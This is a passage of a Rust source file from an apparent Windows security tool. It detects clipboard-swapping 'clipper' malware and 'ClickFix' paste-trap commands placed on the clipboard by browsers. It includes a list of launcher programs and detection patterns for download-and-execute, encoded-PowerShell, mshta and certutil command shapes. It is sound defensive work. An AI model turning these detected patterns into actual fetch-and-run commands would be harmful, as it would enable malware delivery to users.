//! Crypto-address swap guard — "clipper" detection (INTELLIGENCE_BATCH3_PLAN
//! P3, ATT&CK T1115 "Clipboard Data").
//!
//! Clipper malware watches the clipboard and, the instant you copy a wallet
//! address, replaces it with the attacker's. You paste, you pay, it's gone.
//!
//! **Sensor** (Windows): a message-only window on its own thread with
//! `AddClipboardFormatListener` — event-driven, no idle cost. After each
//! change it keeps listening for 150 ms and reports the *first* and *final*
//! content of that burst with the number of writes, because a clipper answers
//! within milliseconds: often before anyone else could read what you copied.
//! Text is read only when it is ≤ 128 characters, and only wallet-shaped
//! values ever leave the listener thread. Nothing is logged or persisted.
//!
//! **Shapes** are matched by hand (no regex crate) and validated where it is
//! cheap: bech32/bech32m checksums (Bitcoin `bc1…`), base58check (Bitcoin
//! `1…`/`3…`, TRON `T…`, SHA-256 via BCrypt), exact shape for Ethereum/EVM
//! and Monero, and 32-byte base58 for Solana (weak alone — only compared
//! Solana to Solana).
//!
//! **The gate** (pure, `ClipGuard::observe`):
//! - *swap*: a wallet address replaced by a **different address of the same
//!   kind** within 2 s, by a program that is **not the one you are using**
//!   (or one that hid itself — no clipboard owner) and isn't a known
//!   clipboard tool (history, sync, remote-desktop clipboard);
//! - *overwritten before it could be read*: two or more writes inside one
//!   150-ms burst, the result a wallet address put there by such a program.

use std::collections::hash_map::DefaultHasher;
use std::hash::{Hash, Hasher};
use std::sync::mpsc::{self, Receiver};

/// A swap counts when the replacement lands within this long.
pub const SWAP_WINDOW_SECS: f64 = 2.0;
/// The address you meant is kept (in memory only) this long for "copy it back".
pub const RESTORE_SECS: f64 = 60.0;
/// Longest clipboard text that is read at all.
pub const MAX_TEXT: usize = 128;

// ── Wallet shapes ──────────────────────────────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum WalletKind {
    Bitcoin,
    Ethereum,
    Tron,
    Monero,
    Solana,
}

impl WalletKind {
    pub fn label(self) -> &'static str {
        match self {
            WalletKind::Bitcoin  => "Bitcoin",
            WalletKind::Ethereum => "Ethereum / EVM",
            WalletKind::Tron     => "TRON",
            WalletKind::Monero   => "Monero",
            WalletKind::Solana   => "Solana",
        }
    }
}

const BASE58: &[u8] = b"123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
const BECH32: &[u8] = b"qpzry9x8gf2tvdw0s3jn54khce6mua7l";

fn is_base58(s: &str) -> bool { !s.is_empty() && s.bytes().all(|b| BASE58.contains(&b)) }

/// Base58 → bytes (leading '1's are leading zero bytes). None on a bad char.
fn base58_decode(s: &str) -> Option<Vec<u8>> {
    let mut out: Vec<u8> = Vec::with_capacity(s.len());
    for c in s.bytes() {
        let mut carry = BASE58.iter().position(|&b| b == c)? as u32;
        for byte in out.iter_mut().rev() {
            carry += (*byte as u32) * 58;
            *byte = (carry & 0xff) as u8;
            carry >>= 8;
        }
        while carry > 0 {
            out.insert(0, (carry & 0xff) as u8);
            carry >>= 8;
        }
    }
    let zeros = s.bytes().take_while(|&b| b == b'1').count();
    let mut v = vec![0u8; zeros];
    v.extend(out.into_iter().skip_while(|&b| b == 0));
    Some(v)
}

fn sha256(data: &[u8]) -> Option<Vec<u8>> {
    let hex = crate::utils::hash::sha256_bytes(data)?;
    (0..hex.len()).step_by(2).map(|i| u8::from_str_radix(hex.get(i..i + 2)?, 16).ok()).collect()
}

/// Base58check with a 21-byte payload whose first byte is one of `versions`.
fn base58check(s: &str, versions: &[u8]) -> bool {
    let Some(b) = base58_decode(s) else { return false };
    if b.len() != 25 || !versions.contains(&b[0]) { return false; }
    match sha256(&b[..21]).and_then(|h| sha256(&h)) {
        Some(h) => h[..4] == b[21..],
        None => false,
    }
}

fn bech32_polymod(values: &[u8]) -> u32 {
    const GEN: [u32; 5] = [0x3b6a_57b2, 0x2650_8e6d, 0x1ea1_19fa, 0x3d42_33dd, 0x2a14_62b3];
    let mut chk: u32 = 1;
    for &v in values {
        let top = chk >> 25;
        chk = ((chk & 0x1ff_ffff) << 5) ^ v as u32;
        for (i, g) in GEN.iter().enumerate() {
            if (top >> i) & 1 == 1 { chk ^= g; }
        }
    }
    chk
}

/// A valid bech32 (BIP-173) or bech32m (BIP-350) Bitcoin mainnet address.
fn is_bech32_btc(s: &str) -> bool {
    if s.len() < 14 || s.len() > 74 { return false; }
    let lower = s.to_ascii_lowercase();
    if s != lower && s != s.to_ascii_uppercase() { return false; } // mixed case is invalid
    let Some(data) = lower.strip_prefix("bc1") else { return false };
    let mut values: Vec<u8> = vec![3, 3, 0, 2, 3]; // hrp "bc" expanded: [b>>5.., 0, b&31..]
    for c in data.bytes() {
        match BECH32.iter().position(|&b| b == c) { Some(p) => values.push(p as u8), None => return false }
    }
    let pm = bech32_polymod(&values);
    pm == 1 || pm == 0x2bc8_30a3
}

/// Which kind of wallet address `text` is (whitespace around it ignored).
pub fn wallet_kind(text: &str) -> Option<WalletKind> {
    let s = text.trim();
    if s.is_empty() || s.len() > MAX_TEXT || s.contains(char::is_whitespace) { return None; }
    if let Some(hex) = s.strip_prefix("0x") {
        return (hex.len() == 40 && hex.bytes().all(|b| b.is_ascii_hexdigit())).then_some(WalletKind::Ethereum);
    }
    // `get`, not a byte slice: copied text is anything ("naïve", an emoji), and
    // slicing inside a character panicked the clipboard thread for the session.
    if s.get(..3).map_or(false, |p| p.eq_ignore_ascii_case("bc1")) {
        return is_bech32_btc(s).then_some(WalletKind::Bitcoin);
    }
    if s.len() == 95 && matches!(s.as_bytes()[0], b'4' | b'8')
        && (s.as_bytes()[1].is_ascii_digit() || matches!(s.as_bytes()[1], b'A' | b'B')) && is_base58(s) {
        return Some(WalletKind::Monero);
    }
    if s.len() == 34 && s.starts_with('T') && base58check(s, &[0x41]) { return Some(WalletKind::Tron); }
    if (25..=35).contains(&s.len()) && matches!(s.as_bytes()[0], b'1' | b'3') && base58check(s, &[0x00, 0x05]) {
        return Some(WalletKind::Bitcoin);
    }
    if (32..=44).contains(&s.len()) && is_base58(s) && base58_decode(s).map_or(false, |b| b.len() == 32) {
        return Some(WalletKind::Solana);
    }
    None
}

/// "bc1q…7h3k" — enough to see a swap, not enough to be the address.
pub fn shorten(addr: &str) -> String {
    let s = addr.trim();
    let n = s.chars().count();
    if n <= 10 { return s.to_string(); }
    let head: String = s.chars().take(6).collect();
    let tail: String = s.chars().skip(n - 4).collect();
    format!("{}\u{2026}{}", head, tail)
}

fn value_hash(s: &str) -> u64 {
    let mut h = DefaultHasher::new();
    s.trim().hash(&mut h);
    h.finish()
}

// ── Events and the gate ────────────────────────────────────────────

/// A wallet address on the clipboard (the only content that leaves the
/// listener thread).
#[derive(Debug, Clone)]
pub struct WalletValue {
    pub kind:  WalletKind,
    pub hash:  u64,
    pub short: String,
    /// The address itself: kept only for "copy the address you meant".
    pub full:  String,
}

impl WalletValue {
    pub fn of(text: &str) -> Option<Self> {
        let kind = wallet_kind(text)?;
        Some(Self { kind, hash: value_hash(text), short: shorten(text), full: text.trim().to_string() })
    }
}

/// Who wrote the clipboard.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Writer {
    /// 0 = no owner (the writer hid itself).
    pub pid:  u32,
    /// Image path of the owner ("" if unknown).
    pub path: String,
    /// The program you were using at that moment (pid, image path).
    pub foreground_pid:  u32,
    pub foreground_path: String,
    /// The writer is an svchost hosting Windows' own clipboard service
    /// (cbdhsvc: history / cloud clipboard), per the Service Control Manager.
    pub clipboard_service: bool,
}

/// One burst of clipboard changes (≥ 1 write within 150 ms).
#[derive(Debug, Clone)]
pub struct ClipEvent {
    pub at:     f64,
    /// Writes seen in the burst (clipboard update notifications).
    pub writes: u32,
    /// Content after the first write, and at the end of the burst.
    pub first:  Option<WalletValue>,
    pub last:   Option<WalletValue>,
    /// The writer of the first content and of the final content.
    pub first_writer: Writer,
    pub last_writer:  Writer,
}

/// A detected swap.
#[derive(Debug, Clone, PartialEq)]
pub struct SwapFinding {
    pub kind:     WalletKind,
    /// Shortened addresses: what you copied (None if never readable) → what it became.
    pub from:     Option<String>,
    pub to:       String,
    /// The address you meant, for "copy it back" (None if never readable).
    pub original: Option<String>,
    pub writer_pid:  u32,
    pub writer_path: String,
    pub severity: u8,
    /// The first read already showed the replacement (it swapped faster
    /// than anything could read your copy).
    pub overwritten: bool,
}

/// Programs that legitimately write the clipboard from the background:
/// clipboard history and sync, remote-desktop and VM clipboard bridges,
/// clipboard managers.
const CLIPBOARD_TOOLS: &[&str] = &[
    "rdpclip.exe", "vmtoolsd.exe", "vboxtray.exe", "prl_cc.exe", "prl_tools.exe",
    "textinputhost.exe", "phoneexperiencehost.exe", "yourphone.exe",
    "ditto.exe", "clipboardfusion.exe", "copyq.exe", "clipdiary.exe", "clipclip.exe", "1clipboard.exe",
];

fn exe(path: &str) -> String { crate::core::identity::exe_name(path) }

/// May this writer put a wallet address on the clipboard from the background?
fn allowed_writer(w: &Writer) -> bool {
    let name = exe(&w.path);
    // A name is not an identity: a clipboard tool passes only where nothing
    // could have planted it without an admin prompt (a "ditto.exe" in AppData,
    // per-user installs included, may be a clipper wearing its name).
    let class = crate::core::identity::classify_path(&w.path, &crate::core::identity::system_drive());
    if CLIPBOARD_TOOLS.contains(&name.as_str()) && !class.replaceable()
        && class != crate::core::identity::PathClass::Unknown { return true; }
    // Windows' own clipboard service runs in svchost — only that one: the real
    // svchost.exe, hosting cbdhsvc. Any other svchost writing a wallet address
    // from the background is judged like everything else (hollowed / injected).
    if name == "svchost.exe" && w.clipboard_service && is_system_svchost(&w.path) { return true; }
    false
}

/// `%SystemRoot%\System32\svchost.exe` exactly.
fn is_system_svchost(path: &str) -> bool {
    let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
    path.replace('/', "\\").eq_ignore_ascii_case(&format!(r"{}\System32\svchost.exe", root.trim_end_matches('\\')))
}

/// Written by the program in front of you (or can't be told apart).
fn foreground_writer(w: &Writer) -> bool {
    if w.pid != 0 && w.pid == w.foreground_pid { return true; }
    // UWP apps draw inside ApplicationFrameHost: the foreground can't be
    // matched to the app's own process, so don't judge (Truth).
    exe(&w.foreground_path) == "applicationframehost.exe"
}

fn suspicious_writer(w: &Writer) -> bool { !foreground_writer(w) && !allowed_writer(w) }

#[derive(Debug, Clone)]
struct Seen {
    at:    f64,
    value: WalletValue,
}

/// The last wallet address seen, and nothing else.
#[derive(Debug, Default)]
pub struct ClipGuard {
    last: Option<Seen>,
}

impl ClipGuard {
    pub fn new() -> Self { Self::default() }

    /// Forget the last address once the swap window has passed: the full
    /// text is never held longer than it can matter.
    pub fn expire(&mut self, now: f64) {
        if self.last.as_ref().map_or(false, |s| now - s.at > SWAP_WINDOW_SECS) { self.last = None; }
    }

    pub fn observe(&mut self, ev: ClipEvent) -> Option<SwapFinding> {
        let prev = self.last.take().filter(|s| ev.at - s.at <= SWAP_WINDOW_SECS);
        let finding = self.judge(prev.as_ref(), &ev);
        // Remember only the final wallet value (none if the clipboard moved on).
        self.last = ev.last.clone().map(|value| Seen { at: ev.at, value });
        finding
    }

    fn judge(&self, prev: Option<&Seen>, ev: &ClipEvent) -> Option<SwapFinding> {
        let last = ev.last.as_ref()?;
        let w = &ev.last_writer;
        if !suspicious_writer(w) { return None; }
        let swapped = |from: &WalletValue| from.kind == last.kind && from.hash != last.hash;
        // The replaced value: the first read of this burst, else the last
        // wallet seen within the window.
        let from = ev.first.as_ref().filter(|f| swapped(f))
            .or_else(|| prev.map(|p| &p.value).filter(|p| swapped(p)));
        let finding = |from: Option<&WalletValue>, severity: u8, overwritten: bool| SwapFinding {
            kind: last.kind, from: from.map(|f| f.short.clone()), to: last.short.clone(),
            original: from.map(|f| f.full.clone()), writer_pid: w.pid, writer_path: w.path.clone(),
            severity, overwritten,
        };
        if let Some(f) = from {
            return Some(finding(Some(f), 90, false));
        }
        // Never saw what you copied: several writes in one burst, ending in
        // a wallet address from a background program. Solana is too weak a
        // shape to stand alone.
        if ev.writes >= 2 && last.kind != WalletKind::Solana
            && ev.first.as_ref().map_or(true, |f| f.hash == last.hash) {
            return Some(finding(None, 70, true));
        }
        None
    }
}

// ── Paste traps ("ClickFix", ATT&CK T1204.004) ─────────────────────
//
// A web page puts a command on the clipboard and tells you to paste it into
// Run, a terminal or Explorer's address bar. Nothing is downloaded until you
// do. When a browser writes the clipboard, the text is checked for the shape
// of such a command: it starts with a program that runs things, and it
// fetches or unscrambles code and then runs it. The text is judged on the
// listener thread and dropped there.

/// Longest clipboard text a browser wrote that is looked at.
pub const MAX_PASTE: usize = 8192;

/// What a browser put on the clipboard: never the text itself.
#[derive(Debug, Clone, PartialEq)]
pub struct PasteTrap {
    pub at:     f64,
    /// What the command would do, in plain words.
    pub does:   &'static str,
    /// Identifies the text, so "clear it" never wipes something copied since.
    pub hash:   u64,
    pub writer: Writer,
}

/// Programs a pasted line can start with and have Windows run something.
const STARTERS: &[&str] = &[
    "powershell", "pwsh", "cmd", "mshta", "curl", "wget", "certutil", "bitsadmin", "msiexec", "rundll32",
    "regsvr32", "wscript", "cscript", "conhost", "forfiles", "irm", "iwr", "iex", "invoke-restmethod",
    "invoke-webrequest", "invoke-expression", "start", "explorer", "wmic", "ssh", "finger", "nslookup",
];

/// Which paste trap was last said. A page that rewrites the clipboard over and
/// over warns once; once the clipboard has held something else (or was
/// cleared), the same command warns again.
#[derive(Debug, Default)]
struct Warned(Option<u64>);

impl Warned {
    /// `trap` = the hash of the trap on the clipboard now, if there is one.
    /// True when it should be said.
    fn say(&mut self, trap: Option<u64>) -> bool {
        let new = trap.is_some() && self.0 != trap;
        self.0 = trap;
        new
    }
}

/// `word` in `text`, not as part of a longer word.
fn has_word(text: &str, word: &str) -> bool {
    text.match_indices(word).any(|(i, _)| {
        let edge = |c: Option<char>| c.map_or(true, |c| !c.is_alphanumeric());
        edge(text[..i].chars().next_back()) && edge(text[i + word.len()..].chars().next())
    })
}

fn any_word(text: &str, words: &[&str]) -> bool { words.iter().any(|w| has_word(text, w)) }

/// Lower-case, one space between words, without the characters used to hide a
/// command from plain matching (cmd's `^`, PowerShell's backtick, quotes).
fn plain_command(text: &str) -> String {
    let kept: String = text.chars().filter(|c| !matches!(c, '^' | '`' | '"' | '\'')).collect();
    kept.split_whitespace().collect::<Vec<_>>().join(" ").to_lowercase()
}

/// Does the line start like something you would run, not like prose?
fn starts_a_command(line: &str) -> bool {
    let first = line.trim_start_matches(['&', '(', ' ', '@']);
    if first.starts_with('$') || first.starts_with("%comspec%") { return true; }
    let token = first.split([' ', '(', ';', '|', '&']).next().unwrap_or("");
    let name = token.rsplit(['\\', '/']).next().unwrap_or(token);
    STARTERS.contains(&name.strip_suffix(".exe").unwrap_or(name))
}

/// `-e`, `-ec`, `-enc`, `-encodedcommand` … followed by a long base64 blob.
fn encoded_command(line: &str) -> bool {
    let words: Vec<&str> = line.split(' ').collect();
    words.windows(2).any(|w| {
        let flag = w[0].strip_prefix(['-', '/']).unwrap_or("");
        !flag.is_empty() && (flag == "ec" || "encodedcommand".starts_with(flag))
            && w[1].len() >= 16 && w[1].chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '='))
    })
}

/// Is something piped into an interpreter that would run it? Python given its
/// own script (`-c`, `-m`) only reads what is piped in.
fn piped_into_interpreter(line: &str) -> bool {
    line.split('|').skip(1).any(|p| any_word(p, &["cmd", "powershell", "pwsh", "sh", "bash", "iex"])
        || (any_word(p, &["python", "python3"]) && !p.split(' ').any(|w| w == "-c" || w == "-m")))
}

/// Does a later part of the line run something: a launcher, or a file of a
/// kind Windows runs? Addresses are blanked first, so a `&` or `.exe` inside
/// one isn't read as a command.
fn then_runs(line: &str) -> bool {
    let bare = line.split(' ').map(|w| if w.contains("://") { "url" } else { w }).collect::<Vec<_>>().join(" ");
    bare.split(['&', ';', '|']).skip(1).any(|p| {
        let p = p.trim_start();
        ["start ", "start-process ", "invoke-item ", "ii ", "call ", "cmd", "powershell"].iter().any(|s| p.starts_with(s))
            || p.split(' ').next().map_or(false, |w| {
                [".exe", ".bat", ".cmd", ".vbs", ".ps1", ".hta", ".msi", ".scr", ".js", ".wsf"].iter().any(|e| w.ends_with(e))
            })
    })
}

/// What `text` would do if pasted, when it is shaped like a paste trap.
pub fn paste_trap(text: &str) -> Option<&'static str> {
    let t = plain_command(text);
    if t.is_empty() || !starts_a_command(&t) { return None; }
    let url = t.contains("http://") || t.contains("https://");
    // \\host\share: code from another computer.
    let share = t.match_indices(r"\\").any(|(i, _)| t[i + 2..].starts_with(|c: char| c.is_ascii_alphanumeric()));
    let ps = any_word(&t, &["powershell", "pwsh"]);
    let fetches = any_word(&t, &["irm", "iwr", "invoke-restmethod", "invoke-webrequest", "downloadstring", "start-bitstransfer"])
        || t.contains("net.webclient");
    let evaluates = any_word(&t, &["iex", "invoke-expression"]) || t.contains("[scriptblock]::create");

    if ps && encoded_command(&t) { return Some("runs a scrambled (encoded) PowerShell command"); }
    if (fetches && evaluates) || (evaluates && (url || t.contains("frombase64string"))) {
        return Some("downloads or unscrambles a script and runs it");
    }
    if t.contains("downloadfile") && (any_word(&t, &["start-process", "start"]) || t.contains("; &")) {
        return Some("downloads a program and runs it");
    }
    // Saved to a file first, then run: `iwr … -outfile x; .\x`.
    if fetches && (t.contains("-outfile") || t.contains(" -o ")) && then_runs(&t) {
        return Some("downloads a program and runs it");
    }
    if has_word(&t, "mshta") && (url || share || t.contains("javascript:") || t.contains("vbscript:")) {
        return Some("runs a web page as a program (mshta)");
    }
    if any_word(&t, &["curl", "wget"]) && url && (piped_into_interpreter(&t) || then_runs(&t)) {
        return Some("downloads a file and runs it");
    }
    // Commands handed back by a lookup tool, then run.
    if any_word(&t, &["finger", "nslookup"]) && piped_into_interpreter(&t) {
        return Some("fetches text from another computer and runs it");
    }
    if any_word(&t, &["wscript", "cscript"]) && (url || share) { return Some("runs a script from another computer"); }
    if has_word(&t, "certutil") && ((t.contains("-urlcache") && url) || t.contains("-decode")) {
        return Some("fetches or unpacks a hidden file with a Windows certificate tool");
    }
    if has_word(&t, "bitsadmin") && url { return Some("downloads a file with a Windows transfer tool"); }
    if has_word(&t, "msiexec") && url { return Some("installs a program straight from the internet"); }
    if any_word(&t, &["rundll32", "regsvr32"]) && (url || share) { return Some("loads code from another computer"); }
    if ps && url && (t.contains("-w hidden") || t.contains("-w h ") || t.contains("-windowstyle hidden")) {
        return Some("reaches the internet from a hidden PowerShell window");
    }
    None
}

/// Did a web page put this there? A browser owns the clipboard, or nothing
/// does while a browser is in front.
pub fn from_a_browser(w: &Writer) -> bool {
    let browser = |p: &str| crate::core::webservice::BROWSERS.contains(&exe(p).as_str());
    browser(&w.path) || (w.pid == 0 && browser(&w.foreground_path))
}

/// What `clear_if_still` found.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Cleared {
    /// The command was there and the clipboard was emptied.
    Emptied,
    /// Something else is on the clipboard now: left as it is.
    AlreadyGone,
    /// Windows wouldn't open or empty it.
    Refused,
}

impl Cleared {
    /// The banner's note, and whether the command is off the clipboard.
    pub fn words(self) -> (&'static str, bool) {
        match self {
            Cleared::Emptied => ("cleared \u{2014} close that page", true),
            Cleared::AlreadyGone => ("the clipboard holds something else now, so it was left alone \u{2014} close that page", true),
            Cleared::Refused => ("Windows wouldn't open the clipboard \u{2014} copy something else over it", false),
        }
    }
}

/// Empty the clipboard, but only if it still holds the text of `hash`.
pub fn clear_if_still(hash: u64) -> Cleared {
    #[cfg(windows)]
    { listener::clear_if_still(hash) }
    #[cfg(not(windows))]
    { let _ = hash; Cleared::Refused }
}

// ── The listener (Windows) ─────────────────────────────────────────

/// Background clipboard listener. `drain()` returns bursts; nothing but
/// wallet-shaped values ever crosses the channel. `drain_traps()` returns
/// paste traps, without their text.
pub struct ClipboardWatch {
    rx: Option<Receiver<ClipEvent>>,
    traps: Option<Receiver<PasteTrap>>,
    /// Why it isn't running.
    pub error: Option<String>,
}

impl ClipboardWatch {
    pub fn spawn() -> Self {
        #[cfg(windows)]
        {
            let (tx, rx) = mpsc::channel();
            let (trap_tx, traps) = mpsc::channel();
            let (ready_tx, ready_rx) = mpsc::channel();
            let failed = |why: &str| Self { rx: None, traps: None, error: Some(why.to_string()) };
            let spawned = std::thread::Builder::new().name("clipboard-watch".into())
                .spawn(move || listener::run(tx, trap_tx, ready_tx));
            if spawned.is_err() { return failed("couldn't start the clipboard listener"); }
            return match ready_rx.recv_timeout(std::time::Duration::from_secs(3)) {
                Ok(Ok(())) => Self { rx: Some(rx), traps: Some(traps), error: None },
                Ok(Err(e)) => failed(&e),
                Err(_) => failed("the clipboard listener didn't start"),
            };
        }
        #[cfg(not(windows))]
        { let _ = mpsc::channel::<ClipEvent>(); Self { rx: None, traps: None, error: Some("needs Windows".into()) } }
    }

    pub fn is_running(&self) -> bool { self.rx.is_some() }

    pub fn drain(&self) -> Vec<ClipEvent> {
        match &self.rx { Some(rx) => rx.try_iter().collect(), None => Vec::new() }
    }

    pub fn drain_traps(&self) -> Vec<PasteTrap> {
        match &self.traps { Some(rx) => rx.try_iter().collect(), None => Vec::new() }
    }
}

#[cfg(windows)]
mod listener {
    use super::*;
    use std::ffi::c_void;
    use std::sync::atomic::{AtomicU32, Ordering};
    use std::sync::mpsc::Sender;

    type Hwnd = isize;
    type WndProc = unsafe extern "system" fn(Hwnd, u32, usize, isize) -> isize;

    /// WNDCLASSEXW — 80 bytes on x64 (C probe, SDK 10.0.26100: lpszClassName @64).
    #[repr(C)]
    pub(super) struct WndClassExW {
        pub cb_size: u32, pub style: u32, pub wnd_proc: Option<WndProc>,
        pub cls_extra: i32, pub wnd_extra: i32, pub instance: isize, pub icon: isize,
        pub cursor: isize, pub background: isize, pub menu_name: *const u16,
        pub class_name: *const u16, pub icon_sm: isize,
    }

    /// MSG — 48 bytes on x64 (C probe: pt @36).
    #[repr(C)]
    pub(super) struct Msg {
        pub hwnd: Hwnd, pub message: u32, pub wparam: usize, pub lparam: isize,
        pub time: u32, pub pt_x: i32, pub pt_y: i32, pub private: u32,
    }

    const WM_CLIPBOARDUPDATE: u32 = 0x031D;
    const CF_UNICODETEXT: u32 = 13;
    const HWND_MESSAGE: Hwnd = -3;
    const PM_REMOVE: u32 = 1;
    const QS_ALLINPUT: u32 = 0x04FF;
    const WAIT_TIMEOUT: u32 = 0x102;
    /// Keep listening this long after a change (a clipper answers in ms).
    const BURST_MS: u32 = 150;

    #[link(name = "user32")]
    extern "system" {
        fn RegisterClassExW(c: *const WndClassExW) -> u16;
        fn CreateWindowExW(ex: u32, class: *const u16, name: *const u16, style: u32, x: i32, y: i32, w: i32, h: i32,
                           parent: Hwnd, menu: isize, inst: isize, param: *mut c_void) -> Hwnd;
        fn DefWindowProcW(h: Hwnd, m: u32, w: usize, l: isize) -> isize;
        fn AddClipboardFormatListener(h: Hwnd) -> i32;
        fn GetMessageW(m: *mut Msg, h: Hwnd, min: u32, max: u32) -> i32;
        fn PeekMessageW(m: *mut Msg, h: Hwnd, min: u32, max: u32, remove: u32) -> i32;
        fn DispatchMessageW(m: *const Msg) -> isize;
        fn MsgWaitForMultipleObjects(n: u32, handles: *const isize, all: i32, ms: u32, mask: u32) -> u32;
        fn GetClipboardOwner() -> Hwnd;
        fn GetForegroundWindow() -> Hwnd;
        fn GetWindowThreadProcessId(h: Hwnd, pid: *mut u32) -> u32;
        fn IsClipboardFormatAvailable(f: u32) -> i32;
        fn OpenClipboard(h: Hwnd) -> i32;
        fn CloseClipboard() -> i32;
        fn GetClipboardData(f: u32) -> isize;
        fn EmptyClipboard() -> i32;
    }
    #[link(name = "kernel32")]
    extern "system" {
        fn GetModuleHandleW(name: *const u16) -> isize;
        fn GlobalLock(h: isize) -> *const u16;
        fn GlobalUnlock(h: isize) -> i32;
        fn GlobalSize(h: isize) -> usize;
    }

    /// Clipboard updates dispatched to the window since last taken.
    static NOTES: AtomicU32 = AtomicU32::new(0);

    unsafe extern "system" fn wnd_proc(h: Hwnd, m: u32, w: usize, l: isize) -> isize {
        if m == WM_CLIPBOARDUPDATE {
            NOTES.fetch_add(1, Ordering::SeqCst);
            return 0;
        }
        DefWindowProcW(h, m, w, l)
    }

    fn pid_of(h: Hwnd) -> u32 {
        if h == 0 { return 0; }
        let mut pid = 0u32;
        unsafe { GetWindowThreadProcessId(h, &mut pid) };
        pid
    }

    /// The clipboard's text if it is short enough to be an address — read,
    /// classified, and dropped here unless it is wallet-shaped.
    fn read_wallet(me: Hwnd) -> Option<WalletValue> {
        unsafe {
            if IsClipboardFormatAvailable(CF_UNICODETEXT) == 0 { return None; }
            // The writer may still hold the clipboard for a moment.
            let mut opened = false;
            for _ in 0..5 {
                if OpenClipboard(me) != 0 { opened = true; break; }
                std::thread::sleep(std::time::Duration::from_millis(4));
            }
            if !opened { return None; }
            let mut out = None;
            let h = GetClipboardData(CF_UNICODETEXT);
            if h != 0 {
                let units = GlobalSize(h) / 2;
                let p = GlobalLock(h);
                if !p.is_null() {
                    // Up to MAX_TEXT + 1 units (+ trailing whitespace slack):
                    // anything longer is not an address and is never copied out.
                    let cap = units.min(MAX_TEXT + 8);
                    let s = std::slice::from_raw_parts(p, cap);
                    let n = s.iter().position(|&u| u == 0).unwrap_or(cap);
                    if n < cap || units <= cap {
                        let text = String::from_utf16_lossy(&s[..n]);
                        out = WalletValue::of(&text);
                    }
                    GlobalUnlock(h);
                }
            }
            CloseClipboard();
            out
        }
    }

    unsafe fn open(me: Hwnd) -> bool {
        (0..5).any(|i| {
            if i > 0 { std::thread::sleep(std::time::Duration::from_millis(4)); }
            OpenClipboard(me) != 0
        })
    }

    /// The text up to `MAX_PASTE` units, with the clipboard already open.
    unsafe fn open_text() -> Option<String> {
        let h = GetClipboardData(CF_UNICODETEXT);
        if h == 0 { return None; }
        let units = GlobalSize(h) / 2;
        let p = GlobalLock(h);
        if p.is_null() { return None; }
        let s = std::slice::from_raw_parts(p, units.min(MAX_PASTE));
        let n = s.iter().position(|&u| u == 0).unwrap_or(s.len());
        let text = String::from_utf16_lossy(&s[..n]);
        GlobalUnlock(h);
        Some(text)
    }

    /// What a browser's text would do if pasted, with the text's hash. The
    /// text never leaves this function.
    fn read_trap(me: Hwnd) -> Option<(&'static str, u64)> {
        unsafe {
            if IsClipboardFormatAvailable(CF_UNICODETEXT) == 0 || !open(me) { return None; }
            let text = open_text();
            CloseClipboard();
            let text = text?;
            paste_trap(&text).map(|does| (does, value_hash(&text)))
        }
    }

    pub(super) fn clear_if_still(hash: u64) -> Cleared {
        unsafe {
            if !open(0) { return Cleared::Refused; }
            let same = open_text().map_or(false, |t| value_hash(&t) == hash);
            // Something else copied since: the trap is already gone.
            let done = if !same { Cleared::AlreadyGone }
                       else if EmptyClipboard() != 0 { Cleared::Emptied }
                       else { Cleared::Refused };
            CloseClipboard();
            done
        }
    }

    fn writer() -> Writer {
        let (pid, fg) = unsafe { (pid_of(GetClipboardOwner()), pid_of(GetForegroundWindow())) };
        let path_of = |p: u32| crate::core::process_resolver::image_path(p).unwrap_or_default();
        let path = path_of(pid);
        // svchost: is it the one hosting the clipboard service? (One SCM
        // snapshot, only when svchost writes — rare.)
        let clipboard_service = crate::core::identity::exe_name(&path) == "svchost.exe" && pid != 0
            && crate::core::services::enumerate().map_or(false, |raw| raw.iter()
                .any(|(p, name, _, _)| *p == pid && name.to_ascii_lowercase().starts_with("cbdhsvc")));
        Writer { pid, path, foreground_pid: fg, foreground_path: path_of(fg), clipboard_service }
    }

    fn now() -> f64 {
        std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap_or_default().as_secs_f64()
    }

    pub(super) fn run(tx: Sender<ClipEvent>, traps: Sender<PasteTrap>, ready: Sender<Result<(), String>>) {
        unsafe {
            let class: Vec<u16> = "ThoughtSlayerClipboardWatch\0".encode_utf16().collect();
            let inst = GetModuleHandleW(std::ptr::null());
            let wc = WndClassExW {
                cb_size: std::mem::size_of::<WndClassExW>() as u32, style: 0, wnd_proc: Some(wnd_proc),
                cls_extra: 0, wnd_extra: 0, instance: inst, icon: 0, cursor: 0, background: 0,
                menu_name: std::ptr::null(), class_name: class.as_ptr(), icon_sm: 0,
            };
            RegisterClassExW(&wc); // 0 if already registered (a second listener) — CreateWindow still works
            let hwnd = CreateWindowExW(0, class.as_ptr(), class.as_ptr(), 0, 0, 0, 0, 0, HWND_MESSAGE, 0, inst, std::ptr::null_mut());
            if hwnd == 0 { let _ = ready.send(Err("couldn't create the clipboard listener window".into())); return; }
            if AddClipboardFormatListener(hwnd) == 0 { let _ = ready.send(Err("Windows refused the clipboard listener".into())); return; }
            let _ = ready.send(Ok(()));
            let mut msg: Msg = std::mem::zeroed();
            let mut warned = Warned::default();
            loop {
                let r = GetMessageW(&mut msg, 0, 0, 0);
                if r == 0 || r == -1 { return; } // WM_QUIT / error
                DispatchMessageW(&msg);
                if NOTES.swap(0, Ordering::SeqCst) == 0 { continue; }
                // A change: read it, then gather the rest of the burst.
                let at = now();
                let first = read_wallet(hwnd);
                let first_writer = writer();
                let (mut last, mut last_writer, mut writes) = (first.clone(), first_writer.clone(), 1u32);
                loop {
                    if MsgWaitForMultipleObjects(0, std::ptr::null(), 0, BURST_MS, QS_ALLINPUT) == WAIT_TIMEOUT { break; }
                    while PeekMessageW(&mut msg, 0, 0, 0, PM_REMOVE) != 0 {
                        if msg.message == 0x0012 { return; } // WM_QUIT
                        DispatchMessageW(&msg);
                    }
                    let n = NOTES.swap(0, Ordering::SeqCst);
                    if n > 0 {
                        writes += n;
                        last = read_wallet(hwnd);
                        last_writer = writer();
                    }
                }
                // Either end of the burst: a clipboard manager re-writing what
                // the page just put there must not hide it.
                let from = [&last_writer, &first_writer].into_iter().find(|w| from_a_browser(w));
